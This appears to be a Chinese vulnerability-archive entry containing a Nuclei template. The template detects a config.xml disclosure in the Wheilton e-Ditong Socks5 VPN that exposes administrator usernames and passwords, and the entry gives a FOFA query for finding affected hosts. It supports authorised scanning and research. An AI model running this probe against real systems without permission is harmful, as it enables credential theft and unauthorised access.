---
title: 'socks5-vpn-config: Socks5 VPN - Sensitive File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: socks5 vpn
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/socks5-vpn-config.yaml
biupoc_url: https://poc.biu.life/ti/xCYGCLW9Y18zIM8CjN74_XZo0zFfCHVBEPTDS__L6TVQxZEbOpSJxL0FeMRNjeSRv7lTx29zzuA-PelkJUb3sOi4cOES3dy3Gnc--z89
references:
- https://www.saury.net/1685.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/1835972.html
---

# socks5-vpn-config: Socks5 VPN - Sensitive File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xCYGCLW9Y18zIM8CjN74_XZo0zFfCHVBEPTDS__L6TVQxZEbOpSJxL0FeMRNjeSRv7lTx29zzuA-PelkJUb3sOi4cOES3dy3Gnc--z89) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：socks5 vpn
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Information Leakage in the Socks5 VPN login system of Wheilton e-Ditong, and the administrator account password can be obtained by visiting a specially crafted URL.

## PoC

```yaml
id: socks5-vpn-config

info:
  name: Socks5 VPN - Sensitive File Disclosure
  author: DhiyaneshDk
  severity: high
  description: |
    Information Leakage in the Socks5 VPN login system of Wheilton e-Ditong, and the administrator account password can be obtained by visiting a specially crafted URL.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E6%83%A0%E5%B0%94%E9%A1%BF%20e%E5%9C%B0%E9%80%9A%20config.xml%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/%E6%83%A0%E5%B0%94%E9%A1%BF/%E6%83%A0%E5%B0%94%E9%A1%BF%20e%E5%9C%B0%E9%80%9A%20config.xml%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md?plain=1
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="惠尔顿-e地通VPN"
  tags: esocks5,exposure,misconfig,files,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/backup/config.xml"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<config>"
          - "password="
          - "username="
        condition: and

      - type: word
        part: header
        words:
          - "application/xml"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bf6867477415225e4aebe963cac70d01a87a7098e4c7ecb7fd7b75261b6e50f302207dd816a71b0b1972529db69bfa731cb1f6bf433096b95580290ddc28259b6f7f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_socks5-vpn-config-socks5-vpn-sensitive-file-disclosure.yaml`](../../pocs/2025/2025_socks5-vpn-config-socks5-vpn-sensitive-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/socks5-vpn-config.yaml
- https://www.saury.net/1685.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/1835972.html
